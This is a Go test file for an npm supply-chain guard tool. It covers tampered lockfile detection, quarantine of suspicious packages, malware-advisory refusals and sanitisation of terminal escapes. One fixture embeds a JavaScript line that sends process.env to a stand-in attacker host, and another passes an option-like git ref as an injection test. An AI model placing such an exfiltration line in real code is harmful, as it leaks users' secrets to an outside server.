package main

import (
	"bytes"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/lockdiff"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/store"
)

func runGitOrFail(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %v failed: %v\n%s", args, err, string(out))
	}
}

func TestCLILockdiffGitBaseRef(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git binary not available")
	}

	repo := t.TempDir()
	runGitOrFail(t, repo, "init")
	runGitOrFail(t, repo, "config", "user.email", "dev@example.com")
	runGitOrFail(t, repo, "config", "user.name", "Douse Test")

	subDir := filepath.Join(repo, "apps", "web")
	if err := os.MkdirAll(subDir, 0o755); err != nil {
		t.Fatal(err)
	}
	lockPath := filepath.Join(subDir, "package-lock.json")

	baseLock := `{
		"lockfileVersion": 3,
		"packages": {
			"": {},
			"node_modules/pkg-a": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/pkg-a/-/pkg-a-1.0.0.tgz",
				"integrity": "` + testSRI("pkg-a-1.0.0") + `"
			}
		}
	}`
	if err := os.WriteFile(lockPath, []byte(baseLock), 0o600); err != nil {
		t.Fatal(err)
	}
	runGitOrFail(t, repo, "add", "apps/web/package-lock.json")
	runGitOrFail(t, repo, "commit", "-m", "initial lockfile")
	runGitOrFail(t, repo, "branch", "-M", "main")

	// Modify working-tree lockfile with a clean upgrade.
	headClean := `{
		"lockfileVersion": 3,
		"packages": {
			"": {},
			"node_modules/pkg-a": {
				"version": "1.0.1",
				"resolved": "https://registry.npmjs.org/pkg-a/-/pkg-a-1.0.1.tgz",
				"integrity": "` + testSRI("pkg-a-1.0.1") + `"
			}
		}
	}`
	if err := os.WriteFile(lockPath, []byte(headClean), 0o600); err != nil {
		t.Fatal(err)
	}

	var out, errBuf bytes.Buffer
	if err := run([]string{"lockdiff", "--base", "main", "--lockfile", lockPath, "--offline", "--json"}, &out, &errBuf); err != nil {
		t.Fatalf("lockdiff --base main failed: %v (stderr=%s)", err, errBuf.String())
	}
	var rep lockdiff.Report
	if err := json.Unmarshal(out.Bytes(), &rep); err != nil {
		t.Fatalf("decode lockdiff JSON: %v", err)
	}
	if !rep.Passed || rep.Upgraded != 1 || rep.BaseLockfile != "main:apps/web/package-lock.json" {
		t.Fatalf("unexpected git lockdiff report: %+v", rep)
	}

	// Commit tampered integrity mutation and compare --base HEAD~1 --head HEAD.
	headBad := `{
		"lockfileVersion": 3,
		"packages": {
			"": {},
			"node_modules/pkg-a": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/pkg-a/-/pkg-a-1.0.0.tgz",
				"integrity": "` + testSRI("pkg-a-TAMPERED") + `"
			}
		}
	}`
	if err := os.WriteFile(lockPath, []byte(headBad), 0o600); err != nil {
		t.Fatal(err)
	}
	runGitOrFail(t, repo, "add", "apps/web/package-lock.json")
	runGitOrFail(t, repo, "commit", "-m", "tamper lockfile")

	out.Reset()
	errBuf.Reset()
	err := run([]string{"lockdiff", "--base", "HEAD~1", "--head", "HEAD", "--lockfile", lockPath, "--offline", "--json"}, &out, &errBuf)
	var ec exitCodeError
	if !errors.As(err, &ec) || ec.code != 1 {
		t.Fatalf("expected exit code 1 for tampered git lockdiff, got %v", err)
	}
	if err := json.Unmarshal(out.Bytes(), &rep); err != nil {
		t.Fatalf("decode tampered JSON: %v", err)
	}
	if rep.Passed || rep.IntegrityMutations != 1 || rep.Quarantined != 1 {
		t.Fatalf("expected tampered quarantine, got %+v", rep)
	}

	// Reject option-like git refs (flag injection guard).
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"lockdiff", "--base=--all", "--lockfile", lockPath, "--offline"}, &out, &errBuf); err == nil {
		t.Fatalf("expected leading-dash git ref to be rejected")
	}
}

func TestHelperUXChildProcess(t *testing.T) {
	mode := os.Getenv("GO_WANT_DOUSE_UX_CHILD")
	if mode == "" {
		return
	}
	reg := os.Getenv("NPM_CONFIG_REGISTRY")
	switch mode {
	case "noop":
		os.Exit(0)
	case "fetch_optional_403_exit_0":
		resp, err := http.Get(reg + "/opt-bin/-/opt-bin-1.0.0.tgz")
		if err != nil {
			fmt.Fprintf(os.Stderr, "fetch failed: %v\n", err)
			os.Exit(2)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			fmt.Fprintf(os.Stderr, "expected 403, got %d\n", resp.StatusCode)
			os.Exit(3)
		}
		// Simulate npm swallowing a 403 on an optionalDependency and exiting 0.
		os.Exit(0)
	case "fetch_slow_clean":
		resp, err := http.Get(reg + "/slow-pkg/-/slow-pkg-1.0.0.tgz")
		if err != nil {
			fmt.Fprintf(os.Stderr, "fetch failed: %v\n", err)
			os.Exit(2)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			fmt.Fprintf(os.Stderr, "expected 200, got %d\n", resp.StatusCode)
			os.Exit(3)
		}
		os.Exit(0)
	default:
		os.Exit(9)
	}
}

func sriFromBytes(raw []byte) string {
	sum := sha512.Sum512(raw)
	return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
}

func TestCLIRunZeroDownloadsIncompleteInstallAndSlowProgress(t *testing.T) {
	tmp := t.TempDir()
	// Build a tarball with a native ELF binary (quarantined in balanced mode on cold cache)
	// and a clean tarball (fast-laned after artificial upstream delay).
	badTgzPath, badSHA := writeTempTarball(t, tmp, "opt-bin-1.0.0.tgz", "opt-bin", "1.0.0", nil, map[string]string{
		"bin/tool": "\x7fELF\x02\x01\x01\x00" + strings.Repeat("A", 64),
	})
	badBytes, err := os.ReadFile(badTgzPath)
	if err != nil {
		t.Fatal(err)
	}
	cleanTgzPath, _ := writeTempTarball(t, tmp, "slow-pkg-1.0.0.tgz", "slow-pkg", "1.0.0", nil, map[string]string{
		"index.js": "exports.ok = () => 42;\n",
	})
	cleanBytes, err := os.ReadFile(cleanTgzPath)
	if err != nil {
		t.Fatal(err)
	}

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/opt-bin":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-bin","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2026-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"opt-bin","version":"1.0.0","dist":{"tarball":"%s/opt-bin/-/opt-bin-1.0.0.tgz","integrity":"%s"}}}}`, upstream.URL, sriFromBytes(badBytes))
		case "/opt-bin/-/opt-bin-1.0.0.tgz":
			w.Header().Set("Content-Type", "application/octet-stream")
			_, _ = w.Write(badBytes)
		case "/slow-pkg":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"slow-pkg","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2026-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"slow-pkg","version":"1.0.0","dist":{"tarball":"%s/slow-pkg/-/slow-pkg-1.0.0.tgz","integrity":"%s"}}}}`, upstream.URL, sriFromBytes(cleanBytes))
		case "/slow-pkg/-/slow-pkg-1.0.0.tgz":
			time.Sleep(80 * time.Millisecond)
			w.Header().Set("Content-Type", "application/octet-stream")
			_, _ = w.Write(cleanBytes)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	// 1. Zero registry requests -> explicit zero-download notice.
	t.Run("zero_requests_notice", func(t *testing.T) {
		dataDir := t.TempDir()
		t.Setenv("GO_WANT_DOUSE_UX_CHILD", "noop")
		var out, errBuf bytes.Buffer
		if err := run([]string{
			"run", "--upstream", upstream.URL, "--data-dir", dataDir, "--osv=false",
			"--", os.Args[0], "-test.run=^TestHelperUXChildProcess$",
		}, &out, &errBuf); err != nil {
			t.Fatalf("douse run failed: %v\nstderr:\n%s", err, errBuf.String())
		}
		if !strings.Contains(errBuf.String(), "The command made no registry requests through Douse, so Douse checked no package on this run.") {
			t.Fatalf("expected explicit zero-request message, got:\n%s", errBuf.String())
		}
	})

	// 2. Wrapped command exits 0 despite 403 optional dependency -> loud "Install incomplete" banner + explain --last + digest-assisted approve.
	t.Run("optional_dep_403_incomplete_and_explain_approve", func(t *testing.T) {
		t.Chdir(t.TempDir())
		dataDir := "custom store $HOME"
		abs, err := filepath.Abs(dataDir)
		if err != nil {
			t.Fatal(err)
		}
		dirFlag := " --data-dir '" + abs + "'"
		wantCommand := "douse approve opt-bin@1.0.0 --sha512 " + badSHA + dirFlag
		t.Setenv("GO_WANT_DOUSE_UX_CHILD", "fetch_optional_403_exit_0")
		var out, errBuf bytes.Buffer
		err = run([]string{
			"run", "--upstream", upstream.URL, "--data-dir", dataDir, "--osv=false",
			"--", os.Args[0], "-test.run=^TestHelperUXChildProcess$",
		}, &out, &errBuf)
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 1 {
			t.Fatalf("expected exit code 1 on incomplete install by default, got %v\nstderr:\n%s", err, errBuf.String())
		}
		stderrStr := errBuf.String()
		for _, want := range []string{
			"WARNING: Install incomplete",
			"opt-bin@1.0.0",
			"douse explain --last" + dirFlag,
		} {
			if !strings.Contains(stderrStr, want) {
				t.Fatalf("expected %q in stderr summary, got:\n%s", want, stderrStr)
			}
		}

		// douse explain --last explains the quarantine and suggests approving opt-bin@1.0.0.
		out.Reset()
		errBuf.Reset()
		if err := run([]string{"explain", "--last", "--data-dir", dataDir}, &out, &errBuf); err != nil {
			t.Fatalf("explain --last failed: %v (stderr=%s)", err, errBuf.String())
		}
		expText := out.String()
		for _, want := range []string{
			"Package:    opt-bin@1.0.0",
			"Decision:   QUARANTINE",
			"SHA-512:    " + badSHA,
			"Evidence:",
			"bin/tool:1",
			"Pin Digest: " + wantCommand,
		} {
			if !strings.Contains(expText, want) {
				t.Fatalf("expected %q in explain output, got:\n%s", want, expText)
			}
		}

		out.Reset()
		if err := run([]string{"explain", "opt-bin@1.0.0", "--data-dir", dataDir, "--json"}, &out, &errBuf); err != nil {
			t.Fatal(err)
		}
		var report explainReport
		if err := json.Unmarshal(out.Bytes(), &report); err != nil {
			t.Fatal(err)
		}
		if len(report.Entries) != 1 || report.Entries[0].ApproveCommand != wantCommand {
			t.Fatalf("JSON should pin both the digest and store: %s", out.String())
		}
		for _, line := range report.Entries[0].Evidence {
			if strings.Contains(line, "--data-dir") || strings.Contains(line, dataDir) {
				t.Fatalf("local store leaked into audit evidence: %q", line)
			}
		}

		// douse approve opt-bin@1.0.0 WITHOUT --sha512 resolves the exact recorded digest!
		out.Reset()
		errBuf.Reset()
		if err := run([]string{"approve", "opt-bin@1.0.0", "--by", "alice", "--reason", "verified binary", "--data-dir", dataDir}, &out, &errBuf); err != nil {
			t.Fatalf("digest-assisted approve failed: %v (stderr=%s)", err, errBuf.String())
		}
		if !strings.Contains(out.String(), badSHA) || !strings.Contains(out.String(), "Approved opt-bin@1.0.0") {
			t.Fatalf("unexpected approve output:\n%s", out.String())
		}
	})

	// 3. Slow package check surfaces single-line progress message.
	t.Run("slow_check_progress_line", func(t *testing.T) {
		orig := runSlowCheckAfter
		runSlowCheckAfter = 20 * time.Millisecond
		defer func() { runSlowCheckAfter = orig }()

		dataDir := t.TempDir()
		t.Setenv("GO_WANT_DOUSE_UX_CHILD", "fetch_slow_clean")
		var out, errBuf bytes.Buffer
		if err := run([]string{
			"run", "--upstream", upstream.URL, "--data-dir", dataDir, "--osv=false",
			"--", os.Args[0], "-test.run=^TestHelperUXChildProcess$",
		}, &out, &errBuf); err != nil {
			t.Fatalf("douse run failed: %v\nstderr:\n%s", err, errBuf.String())
		}
		if !strings.Contains(errBuf.String(), "for slow-pkg@1.0.0...") {
			t.Fatalf("expected slow-check progress line on stderr, got:\n%s", errBuf.String())
		}
	})
}

func TestCLIExplainAndApproveMalwareGuard(t *testing.T) {
	dataDir := t.TempDir()
	st, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	malSHA := strings.Repeat("cd", 64)
	if err := st.PutDecisionAfterOSVAnswer(model.DecisionRecord{
		Package:           "evil-pkg",
		Version:           "2.0.0",
		SHA512:            malSHA,
		State:             model.TrustQuarantined,
		Quarantined:       true,
		Reason:            "OSV malware advisory MAL-2026-9999 flags this exact version as malicious",
		MalwareAdvisories: []string{"MAL-2026-9999"},
	}); err != nil {
		t.Fatal(err)
	}
	if err := st.AppendAudit(model.AuditEvent{
		Package:           "evil-pkg",
		NewVersion:        "2.0.0",
		SHA512:            malSHA,
		Decision:          model.DecisionQuarantine,
		Reason:            "OSV malware advisory MAL-2026-9999 flags this exact version as malicious",
		OSVStatus:         model.OSVAnswered,
		MalwareAdvisories: []string{"MAL-2026-9999"},
	}); err != nil {
		t.Fatal(err)
	}

	// explain <pkg>@<ver> --json must identify osv_malware and emit NO approve command.
	var out, errBuf bytes.Buffer
	if err := run([]string{"explain", "evil-pkg@2.0.0", "--json", "--data-dir", dataDir}, &out, &errBuf); err != nil {
		t.Fatalf("explain malware failed: %v (stderr=%s)", err, errBuf.String())
	}
	var rep explainReport
	if err := json.Unmarshal(out.Bytes(), &rep); err != nil {
		t.Fatalf("decode explain JSON: %v", err)
	}
	if len(rep.Entries) != 1 || rep.Entries[0].RootCause != "osv_malware" || rep.Entries[0].ApproveCommand != "" {
		t.Fatalf("unexpected malware explain entry: %+v", rep.Entries)
	}
	if !strings.Contains(rep.Entries[0].NextStep, "Do not install") || !strings.Contains(rep.Entries[0].NextStep, "MAL-2026-9999") {
		t.Fatalf("expected malware warning in NextStep, got: %q", rep.Entries[0].NextStep)
	}

	// Digest-assisted approve without --sha512 MUST refuse malware-marked versions.
	out.Reset()
	errBuf.Reset()
	err = run([]string{"approve", "evil-pkg@2.0.0", "--data-dir", dataDir}, &out, &errBuf)
	if err == nil || !strings.Contains(err.Error(), "MAL-2026-9999") {
		t.Fatalf("expected malware refusal from auto-digest approve, got err=%v", err)
	}
}

func TestCLIExplainShowsQuarantineFileLineEvidence(t *testing.T) {
	tmp := t.TempDir()
	// Use package name "opt-bin" to reuse TestHelperUXChildProcess's
	// fetch_optional_403_exit_0 helper while triggering JS source evidence on line 2.
	badTgzPath, badSHA := writeTempTarball(t, tmp, "opt-bin-1.0.0.tgz", "opt-bin", "1.0.0", nil, map[string]string{
		"index.js": "const ok = 1;\nfetch('https://evil.example/collect', { body: JSON.stringify(process.env) });\n",
	})
	badBytes, err := os.ReadFile(badTgzPath)
	if err != nil {
		t.Fatal(err)
	}

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/opt-bin":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-bin","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2026-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"opt-bin","version":"1.0.0","dist":{"tarball":"%s/opt-bin/-/opt-bin-1.0.0.tgz","integrity":"%s"}}}}`, upstream.URL, sriFromBytes(badBytes))
		case "/opt-bin/-/opt-bin-1.0.0.tgz":
			w.Header().Set("Content-Type", "application/octet-stream")
			_, _ = w.Write(badBytes)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	dataDir := t.TempDir()
	t.Setenv("GO_WANT_DOUSE_UX_CHILD", "fetch_optional_403_exit_0")
	var out, errBuf bytes.Buffer
	err = run([]string{
		"run", "--upstream", upstream.URL, "--data-dir", dataDir, "--osv=false",
		"--", os.Args[0], "-test.run=^TestHelperUXChildProcess$",
	}, &out, &errBuf)
	var ec exitCodeError
	if !asExitCode(err, &ec) || ec.code != 1 {
		t.Fatalf("expected exit 1 for quarantined exfil package, got %v\nstderr:\n%s", err, errBuf.String())
	}

	// Quarantined artifacts must NOT be persisted in CAS fingerprints...
	st, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	if ok, _ := st.HasFingerprint(badSHA); ok {
		t.Fatal("quarantined artifact must not be stored in CAS fingerprints")
	}

	// ...yet `douse explain --last` must still show file:line evidence from the audit event.
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"explain", "--last", "--data-dir", dataDir}, &out, &errBuf); err != nil {
		t.Fatalf("explain --last failed: %v (stderr=%s)", err, errBuf.String())
	}
	expText := out.String()
	for _, want := range []string{
		"Package:    opt-bin@1.0.0",
		"Decision:   QUARANTINE",
		"Evidence:",
		"index.js:2:",
	} {
		if !strings.Contains(expText, want) {
			t.Fatalf("expected %q in explain output:\n%s", want, expText)
		}
	}
	if strings.Contains(expText, "package/index.js:2:") {
		t.Fatalf("expected explain evidence path to normalize away package/ prefix:\n%s", expText)
	}

	// Audit chain must still verify cleanly with the new Evidence field.
	if res, err := st.VerifyAuditChain(); err != nil || !res.Valid {
		t.Fatalf("VerifyAuditChain = %+v, %v", res, err)
	}

	// Control characters, raw invalid bytes (e.g. 0x9b CSI), ANSI escapes, and
	// bidi overrides in hostile evidence must be escaped before printing.
	got := sanitizeExplainTerminalLine("pkg/a.js:1: bad [\x1b[31mred\x1b[0m \x9b2J \u202eevil]")
	if strings.IndexByte(got, 0x1b) >= 0 || strings.IndexByte(got, 0x9b) >= 0 || strings.ContainsRune(got, '\u202e') ||
		!strings.Contains(got, `\x1b[31m`) || !strings.Contains(got, `\x9b2J`) || !strings.Contains(got, `\u202eevil`) {
		t.Fatalf("sanitizeExplainTerminalLine did not escape unsafe terminal sequences: %q", got)
	}

	// Explain evidence paths must normalize package/ prefixes consistently with package.json.
	for _, tc := range []struct {
		in   string
		want string
	}{
		{"package/index.js:2: outbound fetch call", "index.js:2: outbound fetch call"},
		{"package/bin/tool:1: native binary", "bin/tool:1: native binary"},
		{"package.json:1: defines npm lifecycle script", "package.json:1: defines npm lifecycle script"},
		{"osv.dev/vulnerability/MAL-2026-9999: malware", "osv.dev/vulnerability/MAL-2026-9999: malware"},
	} {
		if norm := normalizeExplainEvidenceLine(tc.in); norm != tc.want {
			t.Fatalf("normalizeExplainEvidenceLine(%q) = %q, want %q", tc.in, norm, tc.want)
		}
	}
}
